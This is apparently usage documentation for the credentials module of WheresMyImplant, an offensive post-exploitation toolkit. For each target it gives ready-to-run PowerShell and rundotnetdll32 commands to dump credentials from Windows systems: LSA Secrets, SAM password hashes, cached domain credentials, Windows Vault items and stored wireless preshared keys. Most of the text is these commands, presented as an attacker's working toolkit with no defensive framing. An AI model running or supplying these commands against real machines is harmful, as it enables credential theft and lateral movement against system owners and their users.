## LSA Secrets
#### Overview<br>
Reads the LSA Secrets (e.g. plaintext service logon credentials) from the Windows Registry. Requires SYSTEM privileges.<Br>
#### PowerShell<br>
`[WheresMyImplant.Credentials]::DumpLSA()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,DumpLSA`<br>

## SAM
#### Overview<br>
Reads the local user password hashes from the registry. Requires SYSTEM privileges.<Br>
#### PowerShell<br>
`[WheresMyImplant.Credentials]::DumpSAM()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,DumpSAM`<br>

## Domain Cached Credentials
#### Overview<br>
Reads the cached Domain User credentials. Requires SYSTEM privileges.<Br>
#### PowerShell<br>
`[WheresMyImplant.Credentials]::DumpDomainCache()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,DumpDomainCache `<br>

## Windows Vault
#### Overview<br>
Reads the Windows Vault for items stored with the DPAPI.<Br>
#### PowerShell<br>
`[WheresMyImplant.Credentials]::DumpVault()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,DumpVault`<br>

## Windows Vault CLI
#### Overview<br>
Reads the Windows Vault for items stored with the DPAPI. Alternative method to accessing the Windows Vault<Br>
#### PowerShell<br>
`[WheresMyImplant.Credentials]::DumpVaultCLI()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,DumpVaultCLI`<br>

## Wireless PreShared Keys
#### Overview<br>
Reads wireless preshared keys from the stored wireless profiles.
#### PowerShell<br>
`[WheresMyImplant.Credentials]::WirelessPreSharedKey()`<br>
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Credentials,WirelessPreSharedKey`<br>